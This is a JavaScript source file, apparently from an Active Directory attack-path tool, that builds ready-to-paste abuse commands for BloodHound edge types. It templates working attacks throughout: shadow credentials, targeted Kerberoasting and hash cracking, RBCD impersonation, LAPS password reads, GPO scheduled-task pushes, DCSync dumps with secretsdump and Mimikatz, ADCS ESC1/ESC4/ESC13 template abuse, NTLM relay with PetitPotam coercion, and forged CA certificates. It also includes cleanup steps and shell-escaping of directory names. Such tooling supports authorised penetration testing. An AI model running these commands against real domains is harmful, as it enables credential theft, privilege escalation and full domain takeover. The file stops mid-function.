function stripDomain(name) {
  if (!name) return "";
  const at = name.indexOf("@");
  return at > 0 ? name.slice(0, at) : name;
}

function samFromPrincipal(name, fallback = "user") {
  const clean = stripDomain((name || "").trim());
  if (!clean) return fallback;
  return clean.replace(/\$$/, "");
}

function computerSam(name, fallback = "TARGET$") {
  const clean = stripDomain((name || "").trim());
  if (!clean) return fallback;
  const host = clean.split(".")[0];
  return host.endsWith("$") ? host : `${host}$`;
}

function domainDN(dom) {
  return String(dom || "corp.local").split(".").filter(Boolean).map((p) => `DC=${p}`).join(",");
}

// targetIdentity names the target for a tool: by account name where it has one, otherwise by DN.
function targetIdentity(ctx) {
  const byDN = ["Domain", "GPO", "CertTemplate", "OU", "Container", "Site", "EnterpriseCA"].includes(ctx.tgtKind);
  return byDN ? dnOf(ctx) : accountOf(ctx);
}

function impacketTargetFlag(ctx) {
  const id = targetIdentity(ctx);
  return ["User", "Group", "Computer", "GMSA"].includes(ctx.tgtKind)
    ? `-target '${id}'`
    : `-target-dn '${id}'`;
}

// Names come from the directory, and the commands below are pasted into a shell. Characters that a
// shell would act on are replaced (PowerShell also takes typographic quotes as quotes, and cmd expands %NAME% inside them), so an object
// named "WS$(...)" cannot run anything. The $ that ends an account name (WS01$, WS01$@CORP) is
// harmless and stays.
const SHELL_UNSAFE = /[\u0000-\u001f\u007f-\u009f`'"\\;&|<>(){}%\u2018-\u201b\u201c-\u201e\u2028\u2029]|\$(?=[^@])/g;

export function commandSafe(name) {
  return String(name || "").replace(SHELL_UNSAFE, "_").replace(/^[-\u2013-\u2015]/, "_");
}

// A name such as "ws1 --log=x" must stay one word, or it adds options to the tool. markName tags the
// characters that split or expand a word outside quotes; quoteNames quotes the tagged words that a
// template left unquoted and removes the tags. Mimikatz splits its lines at double quotes only.
const SPACE_TAG = "\ue000";
const CHAR_TAG = "\ue001";

function markName(name) {
  return name.replace(/[\ue000\ue001]/g, "_").replace(/\s/g, SPACE_TAG).replace(/[*?[\]#~!=^,]/g, `${CHAR_TAG}$&`);
}

const plain = (s) => s.replaceAll(SPACE_TAG, " ").replaceAll(CHAR_TAG, "");

function quoteNames(text) {
  return text.split("\n").map((line) => {
    if (line.startsWith("#")) return plain(line);
    const q = /^[a-z]+::/.test(line) ? '"' : "'";
    return line.replace(/'[^']*'|"[^"]*"|[^\s'"]+/g, (word) =>
      /^['"]/.test(word) || !/[\ue000\ue001]/.test(word) ? plain(word) : `${q}${plain(word)}${q}`);
  }).join("\n");
}

// BH_EDGE_SLUGS maps a KeylineAD edge kind to the slug of its page in the official BloodHound
// Community Edition edge documentation (https://bloodhound.specterops.io/resources/edges/<slug>),
// where SpecterOps keeps the up-to-date Linux and Windows abuse commands. Every slug below was
// verified against the live sitemap. Kinds with no dedicated BH CE page (BadSuccessor, ESC2,
// UnconstrainedDelegation, PasswordInFile, ReadBitLockerRecovery, HasShadowPrincipal,
// SelfGrantDelegation, CreateChild, WriteProperty, GPOAppliesTo) are intentionally absent and fall back to the
// edges overview page.
export const BH_EDGE_SLUGS = {
  AbuseTGTDelegation: "abuse-tgt-delegation", AddKeyCredentialLink: "add-key-credential-link",
  AddMember: "add-member", AddSelf: "add-self", AdminTo: "admin-to", AllExtendedRights: "all-extended-rights",
  AllowedToAct: "allowed-to-act", AllowedToDelegate: "allowed-to-delegate", CanPSRemote: "can-ps-remote",
  CanRDP: "can-rdp", CoerceAndRelayNTLMToADCS: "coerce-and-relay-ntlm-to-adcs",
  CoerceAndRelayNTLMToADCSRPC: "coerce-and-relay-ntlm-to-adcs-rpc", CoerceAndRelayNTLMToLDAP: "coerce-and-relay-ntlm-to-ldap",
  CoerceAndRelayNTLMToLDAPS: "coerce-and-relay-ntlm-to-ldaps", CoerceAndRelayNTLMToSMB: "coerce-and-relay-ntlm-to-smb",
  CoerceToTGT: "coerce-to-tgt", Contains: "contains", CrossForestTrust: "cross-forest-trust", DCSync: "dc-sync",
  DumpSMSAPassword: "dump-smsa-password", Enroll: "enroll", ESC1: "adcs-esc1", ESC3: "adcs-esc3", ESC4: "adcs-esc4",
  ESC6: "adcs-esc6a", ESC9: "adcs-esc9a", ESC10: "adcs-esc10a", ESC13: "adcs-esc13", ESC16: "adcs-esc16",
  ExecuteDCOM: "execute-dcom", ForceChangePassword: "force-change-password", GenericAll: "generic-all",
  GenericWrite: "generic-write", GetChanges: "get-changes", GetChangesAll: "get-changes-all", GoldenCert: "golden-cert",
  GPLink: "gp-link", HasSession: "has-session", HasSIDHistory: "has-sid-history", MemberOf: "member-of",
  Owns: "owns", OwnsLimitedRights: "owns-limited-rights", ReadGMSAPassword: "read-gmsa-password",
  ReadLAPSPassword: "read-laps-password", SameForestTrust: "same-forest-trust", SpoofSIDHistory: "spoof-sid-history",
  WriteAccountRestrictions: "write-account-restrictions", WriteAltSecurityIdentities: "write-alt-security-identities",
  WriteDacl: "write-dacl", WriteGPLink: "write-gp-link", WriteOwner: "write-owner", WriteOwnerLimitedRights: "write-owner-limited-rights",
  WriteSPN: "write-spn", ManageCA: "manage-ca", ManageCertificates: "manage-certificates", SQLAdmin: "sql-admin",
  ESC7: "manage-ca", ESC8: "coerce-and-relay-ntlm-to-adcs", ESC11: "coerce-and-relay-ntlm-to-adcs-rpc"
};

// bloodhoundEdgeURL returns the canonical BloodHound CE documentation URL for an edge kind, or the
// edges overview page when the kind has no dedicated page.
export function bloodhoundEdgeURL(kind) {
  const base = "https://bloodhound.specterops.io/resources/edges/";
  const slug = BH_EDGE_SLUGS[kind];
  return slug ? base + slug : base + "overview";
}

// NO_DC stands where the scan knows no domain controller of the domain a step talks to.
const NO_DC = "<dc>";

// In every context dom is the domain of the account that signs in, the source's, and tgtDom the one
// the target belongs to; dc is a domain controller of tgtDom and homeDC one of dom. They only differ
// between the domains of a multi-domain scan. NetExec takes the server's domain unless told.
const nxcDomain = ({ dom, tgtDom }) => dom === tgtDom ? "" : ` -d ${dom}`;

// login starts a bloodyAD command as the source; as is the same identity for Impacket.
const login = ({ srcSam, dom, dc }) => `bloodyAD -d ${dom} -u '${srcSam}' -p '<pass>' --host ${dc}`;
const as = ({ srcSam, dom }) => `'${dom}/${srcSam}:<pass>'`;

// dnOf is the target's DN from the scan, or a placeholder for it.
function dnOf({ tgtName, tgtKind, tgtDN, tgtDom }) {
  if (tgtDN) return tgtDN;
  return tgtKind === "Domain" ? domainDN(tgtDom) : `<DN of ${stripDomain(tgtName)}>`;
}

// The sAMAccountName of the target, with the $ that computer and gMSA accounts end in.
const accountOf = ({ tgtName, tgtKind }) =>
  tgtKind === "Computer" || tgtKind === "GMSA" ? computerSam(tgtName) : stripDomain(tgtName);

// objectType tells what the target is where the graph only knows it as a container: a site, or one of
// the certificate services objects in the Configuration partition.
export function objectType({ tgtKind, tgtName, rawDN }) {
  if (tgtKind !== "Container") return tgtKind;
  const dn = rawDN || "";
  if (/^CN=[^,]+,CN=Sites,CN=Configuration,/i.test(dn)) return "Site";
  if (/^CN=NTAuthCertificates,CN=Public Key Services,/i.test(dn)) return "NTAuthStore";
  if (/^CN=[^,]+,CN=Certification Authorities,CN=Public Key Services,/i.test(dn)) return "RootCA";
  if (/^CN=[^,]+,CN=Enrollment Services,CN=Public Key Services,/i.test(dn)) return "EnterpriseCA";
  if (/^CN=[^,]+,CN=Certificate Templates,CN=Public Key Services,/i.test(dn)) return "CertTemplate";
  if (/^CN=[^,]+,CN=OID,CN=Public Key Services,/i.test(dn)) return "IssuancePolicy";
  if (/^CN=AdminSDHolder,/i.test(dn) || /^AdminSDHolder\b/i.test(tgtName)) return "AdminSDHolder";
  return "Container";
}

// esc4Template names the template an ESC4 edge is about. The edge runs from whoever can rewrite the
// template to the CA, so the name is in the evidence; older scans have the template as the source.
function esc4Template({ srcKind, srcName, proof }) {
  if (srcKind === "CertTemplate") return stripDomain(srcName);
  const m = /^ESC4: .*? can modify template (.+), published on an NTAuth CA/.exec(proof);
  return m ? m[1] : "<template>";
}

// esc4More is the evidence's list of other templates the same account can rewrite, or "".
const esc4More = (proof) => /, and reconfigure it into ESC1; it can also modify (.+)$/.exec(proof)?.[1] || "";

// The blocks below are the steps for one kind of control over one kind of target. Several edges end in
// the same control, so they share them. Each block names its tool in the title where there is a choice.

// pkinitLinux turns a PFX into a TGT and the account's NT hash with PKINITtools.
function pkinitLinux(acct, dom) {
  return `# Get a TGT with that PFX (PKINITtools)\n` +
    `gettgtpkinit.py -cert-pfx shadow.pfx -pfx-pass '<pfx_password>' -dc-ip <dc_ip> '${dom}/${acct}' shadow.ccache\n` +
    `# Get the NT hash with the AS-REP key that gettgtpkinit.py printed\n` +
    `KRB5CCNAME=shadow.ccache getnthash.py -key <as_rep_key> -dc-ip <dc_ip> '${dom}/${acct}'`;
}

// A computer's own hash gives no remote admin rights, but the computer may ask for a ticket to itself
// in any user's name.
function computerHashLinux({ tgtName, tgtDom: dom }) {
  const host = stripDomain(tgtName);
  return `# Use the computer's NT hash to get an Administrator ticket to it (S4U2Self)\n` +
    `impacket-getST -self -impersonate Administrator -altservice 'cifs/${host}' -hashes ':<computer_nt>' -dc-ip <dc_ip> '${dom}/${computerSam(tgtName)}'\n` +
    useTicketLinux(host, dom);
}
function useTicketLinux(host, dom) {
  return `# Use the ticket: the .ccache file is the one getST just saved\n` +
    `KRB5CCNAME='<ticket>.ccache' impacket-wmiexec -k -no-pass '${dom}/Administrator@${host}'`;
}

function shadowLinux(ctx) {
  const { srcSam, tgtKind, dom, tgtDom } = ctx;
  const acct = accountOf(ctx);
  const py = `pywhisker.py -d ${dom} -u '${srcSam}' -p '<pass>' --dc-ip <dc_ip> --target '${acct}'`;
  return `# Shadow credentials with Certipy: adds a key, logs in, gets the NT hash and removes the key again\n` +
    `certipy shadow auto -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -account '${acct}'\n` +
    `# Or with pywhisker: add a key, and note the DeviceID it prints\n` +
    `${py} --action add --filename shadow --pfx-password '<pfx_password>'\n` +
    `${pkinitLinux(acct, tgtDom)}\n` +
    `# Cleanup after pywhisker: remove that key\n` +
    `${py} --action remove --device-id <device_id>` +
    (tgtKind === "Computer" ? `\n${computerHashLinux(ctx)}` : "");
}
function shadowWindows(ctx) {
  const { tgtName, tgtKind, tgtDom: dom, dc } = ctx;
  const acct = accountOf(ctx);
  const at = dc === NO_DC ? "" : ` /dc:${dc}`;
  return `# Shadow credentials with Whisker: add a key, and note the DeviceID it prints\n` +
    `Whisker.exe add /target:${acct} /domain:${dom}${at}\n` +
    `# Log in with the certificate and password Whisker printed; this also shows the NT hash\n` +
    `Rubeus.exe asktgt /user:${acct} /certificate:<pfx_base64> /password:<pfx_password> /domain:${dom}${at} /getcredentials /show /nowrap /ptt\n` +
    (tgtKind === "Computer"
      ? `# Use the computer's TGT to get an Administrator ticket to it (S4U2Self)\n` +
        `Rubeus.exe s4u /self /impersonateuser:Administrator /altservice:cifs/${stripDomain(tgtName)} /ticket:<tgt_base64> /ptt\n`
      : "") +
    `# Cleanup: remove the key\n` +
    `Whisker.exe remove /target:${acct} /domain:${dom}${at} /deviceid:<device_id>`;
}

function kerberoastLinux({ srcSam, tgtName, dom }) {
  return `# Targeted Kerberoast: sets an SPN, asks for a ticket and removes the SPN again\n` +
    `targetedKerberoast.py -d ${dom} -u '${srcSam}' -p '<pass>' --dc-ip <dc_ip> --request-user '${stripDomain(tgtName)}' -o hashes.txt\n` +
    `# Crack it offline (mode 13100 is an RC4 ticket, 19700 an AES-256 one)\n` +
    `hashcat -m 13100 hashes.txt '<wordlist>'`;
}
function kerberoastWindows({ tgtName }) {
  const tgt = stripDomain(tgtName);
  return `# Targeted Kerberoast: give the account an SPN with PowerView (only if it has none, this replaces the list)\n` +
    `Set-DomainObject -Identity '${tgt}' -Set @{serviceprincipalname='http/kad-check'}\n` +
    `# Ask for its ticket with Rubeus\n` +
    `Rubeus.exe kerberoast /user:${tgt} /nowrap\n` +
    `# Or with PowerView\n` +
    `Get-DomainSPNTicket -SPN 'http/kad-check' -OutputFormat Hashcat\n` +
    `# Cleanup: remove the SPN\n` +
    `Set-DomainObject -Identity '${tgt}' -Clear serviceprincipalname`;
}

function resetLinux(ctx) {
  const { srcSam, dom, tgtDom, dc } = ctx;
  const acct = accountOf(ctx);
  return `# Reset the target account's password\n` +
    `${login(ctx)} set password '${acct}' '<new_pass>'\n` +
    `# Or with Samba's net (add --pw-nt-hash to give an NT hash in place of the password)\n` +
    `net rpc password '${acct}' '<new_pass>' -U '${dom}/${srcSam}%<pass>' -S ${dc}\n` +
    `# Or with Impacket\n` +
    `impacket-changepasswd '${tgtDom}/${acct}@${dc}' -reset -altuser '${dom === tgtDom ? "" : `${dom}/`}${srcSam}' -altpass '<pass>' -newpass '<new_pass>'\n` +
    `# Or with rpcclient\n` +
    `rpcclient -U '${dom}/${srcSam}%<pass>' ${dc} -c 'setuserinfo2 "${acct}" 23 "<new_pass>"'`;
}
function resetWindows(ctx) {
  return `# Reset the target account's password (PowerView)\n` +
    `Set-DomainUserPassword -Identity '${accountOf(ctx)}' -AccountPassword (ConvertTo-SecureString '<new_pass>' -AsPlainText -Force)`;
}

function memberLinux(ctx) {
  const { srcSam, dom, dc } = ctx;
  const grp = stripDomain(ctx.tgtName);
  const net = `-U '${dom}/${srcSam}%<pass>' -S ${dc}`;
  return `# Add an account you control to the target group\n` +
    `${login(ctx)} add groupMember '${grp}' '${srcSam}'\n` +
    `# Or with Samba's net (add --pw-nt-hash to give an NT hash in place of the password)\n` +
    `net rpc group addmem '${grp}' '${srcSam}' ${net}\n` +
    `# Check that it is in, then log in again so the new ticket carries the group\n` +
    `net rpc group members '${grp}' ${net}\n` +
    `# Cleanup: remove the added member\n` +
    `${login(ctx)} remove groupMember '${grp}' '${srcSam}'`;
}
function memberWindows({ srcSam, tgtName }) {
  const grp = stripDomain(tgtName);
  return `# Add an account you control to the target group (PowerView)\n` +
    `Add-DomainGroupMember -Identity '${grp}' -Members '${srcSam}'\n` +
    `# Check that it is in, then log on again so the new ticket carries the group\n` +
    `Get-DomainGroupMember -Identity '${grp}'\n` +
    `# Cleanup: remove the added member\n` +
    `Remove-DomainGroupMember -Identity '${grp}' -Members '${srcSam}'`;
}

function rbcdLinux(ctx) {
  const { tgtName, dom } = ctx;
  const comp = computerSam(tgtName);
  const host = stripDomain(tgtName);
  return `# Step 1: Create attacker computer (needs ms-DS-MachineAccountQuota > 0 or an owned computer hash)\n` +
    `impacket-addcomputer -computer-name '<evilpc$>' -computer-pass '<evil_pass>' -dc-ip <dc_ip> ${as(ctx)}\n` +
    `# Step 2: Allow the attacker computer to delegate to the target (RBCD)\n` +
    `${login(ctx)} add rbcd '${comp}' '<evilpc$>'\n` +
    `# Or with Impacket\n` +
    `impacket-rbcd -delegate-from '<evilpc$>' -delegate-to '${comp}' -action write -dc-ip <dc_ip> ${as(ctx)}\n` +
    `# Step 3: Impersonate Administrator via S4U2Self + S4U2Proxy\n` +
    `impacket-getST -spn 'cifs/${host}' -impersonate Administrator -dc-ip <dc_ip> '${dom}/<evilpc$>:<evil_pass>'\n` +
    `${useTicketLinux(host, dom)}\n` +
    `# Cleanup: remove the RBCD entry\n` +
    `${login(ctx)} remove rbcd '${comp}' '<evilpc$>'\n` +
    `# Cleanup: delete the temporary computer account (may need an admin)\n` +
    `${login({ ...ctx, dc: ctx.homeDC })} remove object 'CN=<evilpc>,CN=Computers,${domainDN(dom)}'`;
}
function rbcdWindows({ tgtName, dom }) {
  const host = stripDomain(tgtName);
  const short = host.split(".")[0];
  return `# Step 1: Create attacker computer with Powermad (needs ms-DS-MachineAccountQuota > 0)\n` +
    `New-MachineAccount -MachineAccount '<evilpc>' -Password (ConvertTo-SecureString '<evil_pass>' -AsPlainText -Force)\n` +
    `# Step 2: Note the accounts that may already delegate to the target: the next step replaces the list\n` +
    `Get-ADComputer '${short}' -Properties PrincipalsAllowedToDelegateToAccount\n` +
    `# Step 3: Allow the attacker computer to delegate to the target (RBCD)\n` +
    `Set-ADComputer '${short}' -PrincipalsAllowedToDelegateToAccount (Get-ADComputer '<evilpc>')\n` +
    `# Step 4: Turn its password into keys\n` +
    `Rubeus.exe hash /password:<evil_pass> /user:<evilpc$> /domain:${dom}\n` +
    `# Step 5: Impersonate Administrator via S4U2Self + S4U2Proxy\n` +
    `Rubeus.exe s4u /user:<evilpc$> /rc4:<evilpc_nt> /impersonateuser:Administrator /msdsspn:cifs/${host} /ptt\n` +
    `# Cleanup: put the old list back (separate several accounts with commas)\n` +
    `Set-ADComputer '${short}' -PrincipalsAllowedToDelegateToAccount '<old_account>'\n` +
    `# Or clear it, if the list was empty\n` +
    `Set-ADComputer '${short}' -Clear msDS-AllowedToActOnBehalfOfOtherIdentity\n` +
    `# Cleanup: delete the temporary computer account (may need an admin)\n` +
    `Remove-ADComputer -Identity '<evilpc>' -Confirm:$false`;
}

function lapsLinux(ctx) {
  const { srcSam, tgtName, dc } = ctx;
  return `# If LAPS manages this computer, read its local administrator password\n` +
    `nxc smb ${stripDomain(tgtName)}${nxcDomain(ctx)} -u '${srcSam}' -p '<pass>' --laps\n` +
    `${login(ctx)} get object '${computerSam(tgtName)}' --attr ms-Mcs-AdmPwd,msLAPS-Password\n` +
    `# Or with Impacket, which also decrypts Windows LAPS passwords\n` +
    `impacket-GetLAPSPassword -computer '${samFromPrincipal(tgtName).split(".")[0]}' -dc-host ${dc} ${as(ctx)}`;
}
function lapsWindows({ tgtName }) {
  const short = stripDomain(tgtName).split(".")[0];
  return `# If Windows LAPS manages this computer, read its local administrator password\n` +
    `Get-LapsADPassword -Identity '${short}' -AsPlainText\n` +
    `# Or with the legacy LAPS module\n` +
    `Get-AdmPwdPassword -ComputerName '${stripDomain(tgtName)}'\n` +
    `# Or read legacy LAPS with PowerView\n` +
    `Get-DomainComputer -Identity '${short}' -Properties cn,ms-mcs-admpwd,ms-mcs-admpwdexpirationtime`;
}

// GroupPolicyBackdoor (gpb.py) takes the task from an .ini file. It keeps what it changed in a state
// folder, which its clean command uses to put the GPO back.
const gpb = ({ srcSam, dom, dc }, cmd) =>
  `python3 gpb.py ${cmd} -d ${dom}${dc === NO_DC ? "" : ` --dc ${dc}`} -u '${srcSam}' -p '<pass>'`;
const GPB_TASK = "modules_templates/ImmediateTask_create.ini";
// The example only writes a file. pyGPOAbuse adds a local administrator when it gets no command.
const TASK_CMD = "whoami > C:\\Windows\\Temp\\kad-check.txt";
// With forUser the task goes in the user half of the GPO, where it runs as that user.
function gpoLinux(ctx, name, forUser = false) {
  const pyg = `pygpoabuse.py ${as(ctx)} -gpo-id '<gpo_guid>'${forUser ? " -user" : ""}`;
  return `# Push an immediate scheduled task to every ${forUser ? "user" : "computer"} the GPO applies to (this one only writes a file)\n` +
    `${pyg} -command '${TASK_CMD}'\n` +
    `# Cleanup after pyGPOAbuse, once the task has run\n` +
    `${pyg} --cleanup\n` +
    `# Or with GroupPolicyBackdoor: set ${forUser ? "type = user, program and arguments" : "program, arguments and a filter for one computer"} in the .ini file first\n` +
    `${gpb(ctx, "gpo inject")} -n '${name}' -m ${GPB_TASK}\n` +
    `# Cleanup after GroupPolicyBackdoor, with the state folder it printed\n` +
    `${gpb(ctx, "gpo clean")} -sf '<state_folder>'`;
}
function gpoWindows(name, forUser = false) {
  return `# Push a scheduled task to every ${forUser ? "user" : "computer"} the GPO applies to (this one only writes a file; it stays in the GPO until you delete it there)\n` +
    `SharpGPOAbuse.exe --Add${forUser ? "User" : "Computer"}Task --TaskName Update --Author NT\\SYSTEM --Command cmd.exe --Arguments "/c ${TASK_CMD}" --GPOName "${name}"\n` +
    `# Or edit the GPO by hand in the Group Policy console: ${forUser ? "User" : "Computer"} Configuration, Preferences, Scheduled Tasks\n` +
    `gpmc.msc`;
}

// gpLinkLinux and gpLinkWindows: a right to write gPLink on an OU, domain or site.
function gpLinkLinux(ctx) {
  const dn = dnOf(ctx);
  const site = objectType(ctx) === "Site";
  return `# Put your task in a GPO you can edit (GroupPolicyBackdoor; set program and arguments in the .ini file first)\n` +
    `${gpb(ctx, "gpo inject")} -n '<your GPO>' -m ${GPB_TASK}\n` +
    `# Link that GPO to the target; the links already there are kept\n` +
    `${gpb(ctx, "links link")} -o '${dn}' -n '<your GPO>'\n` +
    `# Or with bloodyAD, which replaces the whole value: read the links there now\n` +
    `${login(ctx)} get object '${dn}' --attr gPLink\n` +
    `# Then write them back with yours at the end\n` +
    `${login(ctx)} set object '${dn}' gPLink -v '<links_there_now>[LDAP://cn={<GPO_GUID>},cn=policies,cn=system,${domainDN(ctx.tgtDom)};0]'\n` +
    (site ? "" : `# No GPO you can edit: OUned serves a fake one from your host (needs a computer account and a DNS record; copy config.example.ini)\n` +
      `python3 OUned.py --config config.ini\n`) +
    `# Cleanup: remove the link, then take the task out of the GPO\n` +
    `${gpb(ctx, "links unlink")} -o '${dn}' -n '<your GPO>'\n` +
    `${gpb(ctx, "gpo clean")} -sf '<state_folder>'`;
}
function gpLinkWindows(ctx) {
  const dn = dnOf(ctx);
  return `# Put your task in a GPO you can edit\n` +
    `SharpGPOAbuse.exe --AddComputerTask --TaskName Update --Author NT\\SYSTEM --Command cmd.exe --Arguments "/c ${TASK_CMD}" --GPOName "<your GPO>"\n` +
    `# Link that GPO to the target\n` +
    `New-GPLink -Name '<your GPO>' -Target '${dn}'\n` +
    `# Cleanup: remove the link\n` +
    `Remove-GPLink -Name '<your GPO>' -Target '${dn}'\n` +
    `# Cleanup: delete the task from your GPO by hand (Computer Configuration, Preferences, Scheduled Tasks)\n` +
    `gpmc.msc`;
}

// inheritLinux and inheritWindows: control of a container's DACL becomes control of what is inside.
function inheritLinux(ctx, what) {
  const ace = (action) => `impacket-dacledit -action ${action} -rights FullControl -inheritance -principal '${ctx.srcSam}' -target-dn '${dnOf(ctx)}' -dc-host ${ctx.dc} ${as(ctx)}`;
  return `# Give yourself full control of every object in the ${what}, then use the GenericAll steps on any of them (accounts under AdminSDHolder do not inherit it)\n` +
    `${ace("write")}\n` +
    `# Cleanup: remove that ACE\n` +
    `${ace("remove")}`;
}
function inheritWindows(ctx, what) {
  return `# Give yourself full control of every object in the ${what}, then use the GenericAll steps on any of them (accounts under AdminSDHolder do not inherit it)\n` +
    `dsacls '${dnOf(ctx)}' /I:T /G '${ctx.dom}\\${ctx.srcSam}:GA'\n` +
    `# Cleanup: remove it (this drops every ACE the account has on the ${what} itself)\n` +
    `dsacls '${dnOf(ctx)}' /R '${ctx.dom}\\${ctx.srcSam}'`;
}

function dcsyncLinux(ctx) {
  return `# Dump the domain's password hashes (DCSync)\n` +
    `impacket-secretsdump '${ctx.dom}/${ctx.srcSam}:<pass>'@${ctx.dc} -just-dc-ntlm`;
}
function dcsyncWindows({ tgtDom: dom }) {
  return `# Replicate secrets with Mimikatz (DCSync)\n` +
    `lsadump::dcsync /domain:${dom} /user:krbtgt\n` +
    `lsadump::dcsync /domain:${dom} /user:Administrator`;
}

// A template you can write to becomes an ESC1 template. Certipy writes a whole new configuration, its
// DACL included, so it needs full control; with write access alone the settings are changed one by one.
function templateLinux(ctx, full) {
  const { srcSam, tgtName, dom, tgtDom } = ctx;
  const tpl = stripDomain(tgtName);
  const me = `-u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip>`;
  const dn = dnOf(ctx);
  const set = (attr, v) => `${login(ctx)} set object '${dn}' ${attr} -v ${v}\n`;
  const enroll = `# Step 2: Enroll as Administrator\n` +
    `certipy req ${me} -ca '<ca_name>' -template '${tpl}' -upn 'administrator@${tgtDom}' -sid '<administrator_sid>'\n` +
    `# Step 3: Log in with the certificate\n` +
    `certipy auth -pfx administrator.pfx -dc-ip <dc_ip>\n`;
  if (full) {
    return `# Step 1: Back up & convert template into ESC1\n` +
      `certipy template ${me} -template '${tpl}' -write-default-configuration\n` +
      enroll +
      `# Cleanup: restore original template configuration\n` +
      `certipy template ${me} -template '${tpl}' -write-configuration '${tpl}.json'`;
  }
  return `# Note the template's settings first, to put them back later\n` +
    `${login(ctx)} get object '${dn}' --attr msPKI-Certificate-Name-Flag,msPKI-Enrollment-Flag,msPKI-RA-Signature,pKIExtendedKeyUsage,msPKI-Certificate-Application-Policy\n` +
    `# Step 1: Turn it into ESC1: requester names the subject, no approval, no signatures, client logon allowed\n` +
    set("msPKI-Certificate-Name-Flag", 1) + set("msPKI-Enrollment-Flag", 0) + set("msPKI-RA-Signature", 0) +
    set("pKIExtendedKeyUsage", "1.3.6.1.5.5.7.3.2") + set("msPKI-Certificate-Application-Policy", "1.3.6.1.5.5.7.3.2") +
    enroll +
    `# Cleanup: write each old value back the same way\n` +
    `${login(ctx)} set object '${dn}' '<attribute>' -v '<old_value>'`;
}
function templateWindows({ tgtName, tgtDom: dom }) {
  return esc4Windows(stripDomain(tgtName), "<ca>", dom);
}
function esc4Windows(tpl, ca, dom) {
  return `# Step 1: See the template's settings now. Each switch in the next step flips one setting, so leave out those that are already right\n` +
    `Certify.exe enum-templates --template '${tpl}'\n` +
    `# Step 2: Turn '${tpl}' into ESC1: requester names the subject, client logon allowed, no approval, no signatures\n` +
    `Certify.exe manage-template --template '${tpl}' --supply-subject --client-auth --manager-approval --authorized-signatures 0\n` +
    `# Step 3: Request an Administrator certificate (you also need Enroll; manage-template --enroll <your_sid> grants it)\n` +
    `Certify.exe request --ca '<ca_fqdn>\\${ca}' --template '${tpl}' --upn administrator --sid <administrator_sid>\n` +
    `${pfxLoginWindows("administrator", dom)}\n` +
    `# Cleanup: run the switches you used once more to flip them back, with the old number of signatures\n` +
    `Certify.exe manage-template --template '${tpl}' --supply-subject --client-auth --manager-approval --authorized-signatures <old_number>`;
}

// relayToLDAP: the relayed computer changes its own object, for RBCD or for shadow credentials.
function relayToLDAP(ctx, scheme) {
  const { tgtName, tgtDom: dom, dc } = ctx;
  const host = stripDomain(tgtName);
  const relay = `impacket-ntlmrelayx -t ${scheme}://${dc} -smb2support`;
  const admin = login({ srcSam: "<admin>", dom, dc });
  const keys = `pywhisker.py -d ${dom} -u '<admin>' -p '<pass>' --dc-ip <dc_ip> --target '${computerSam(tgtName)}'`;
  return `# Terminal 1: Start ${scheme.toUpperCase()} relay listener for RBCD\n` +
    `${relay} --delegate-access\n` +
    `# Or for shadow credentials\n` +
    `${relay} --shadow-credentials --shadow-target '${computerSam(tgtName)}' --pfx-password '<pfx_password>' --cert-outfile-path shadow\n` +
    `# Terminal 2: Coerce WebDAV authentication toward your listener\n` +
    `PetitPotam.py -u '<user>' -p '<pass>' '<attacker_netbios>@80/x' ${host.toLowerCase()}\n` +
    `# After RBCD: get an Administrator ticket with the computer account the relay created\n` +
    `impacket-getST -spn 'cifs/${host}' -impersonate Administrator -dc-ip <dc_ip> '${dom}/<new_computer$>:<new_computer_pass>'\n` +
    `# After shadow credentials: get the computer's NT hash\n` +
    `certipy auth -pfx shadow.pfx -password '<pfx_password>' -username '${computerSam(tgtName)}' -domain ${dom} -dc-ip <dc_ip>\n` +
    `${computerHashLinux(ctx)}\n` +
    `# Cleanup after RBCD, as an admin: remove the entry and the computer account the relay created\n` +
    `${admin} remove rbcd '${computerSam(tgtName)}' '<new_computer$>'\n` +
    `${admin} remove object 'CN=<new_computer>,CN=Computers,${domainDN(dom)}'\n` +
    `# Cleanup after shadow credentials, as an admin: find the key by its creation time, then remove it\n` +
    `${keys} --action list\n` +
    `${keys} --action remove --device-id <device_id>`;
}

// relayedCertLinux: coerce the target and use the certificate the relay got in its name.
function relayedCertLinux(ctx) {
  return `# Terminal 2: Coerce the target toward your relay\n` +
    `PetitPotam.py -u '<user>' -p '<pass>' <attacker_ip> ${stripDomain(ctx.tgtName).toLowerCase()}\n` +
    `# Step 3: Log in with the certificate the relay saved; this also gives the computer's NT hash\n` +
    `certipy auth -pfx '<target>.pfx' -dc-ip <dc_ip>\n` +
    computerHashLinux(ctx);
}

// Write access to a certificate services object in the directory: publish a template on a CA, make a
// CA certificate of your own trusted, or tie an issuance policy to a group (ESC13).
function pkiLinux(ctx, type) {
  const dn = dnOf(ctx);
  const attr = type === "EnterpriseCA" ? "certificateTemplates" : type === "IssuancePolicy" ? "msDS-OIDToGroupLink" : "cACertificate";
  const read = `# Note the value there now: the next step replaces all of it\n` +
    `${login(ctx)} get object '${dn}' --attr ${attr}${attr === "cACertificate" ? " --raw" : ""}\n`;
  if (type === "EnterpriseCA") {
    return read + `# Publish a template you can abuse (repeat -v for every template already there)\n` +
      `${login(ctx)} set object '${dn}' certificateTemplates -v '<template_there_now>' -v '<template>'\n` +
      `# Then enroll in it, for example as in ESC1\n` +
      `certipy req -u '${ctx.srcSam}@${ctx.dom}' -p '<pass>' -dc-ip <dc_ip> -ca '${stripDomain(ctx.tgtName)}' -template '<template>' -upn 'administrator@${ctx.tgtDom}' -sid '<administrator_sid>'\n` +
      `# Cleanup: put the old list back (repeat -v for every template that was there)\n` +
      `${login(ctx)} set object '${dn}' certificateTemplates -v '<template_there_now>'`;
  }
  if (type === "IssuancePolicy") {
    return read + `# Tie the policy to an empty universal group with rights you want; certificates with this policy then carry it (ESC13)\n` +
      `${login(ctx)} set object '${dn}' msDS-OIDToGroupLink -v '<DN of the group>'\n` +
      `# Cleanup: remove the link (add -v with the old value if there was one)\n` +
      `${login(ctx)} set object '${dn}' msDS-OIDToGroupLink`;
  }
  return read + `# Add your own CA certificate (logons need it here and in ${type === "RootCA" ? "NTAuthCertificates" : "Certification Authorities"} too; repeat the first -v for every certificate already there)\n` +
    `${login(ctx)} set object '${dn}' cACertificate --raw --b64 -v '<certificate_there_now_b64>' -v '<your_ca_certificate_b64>'\n` +
    `# Then forge a certificate with your CA's key and log in\n` +
    `certipy forge -ca-pfx '<your_ca>.pfx' -upn 'administrator@${ctx.tgtDom}' -sid '<administrator_sid>'\n` +
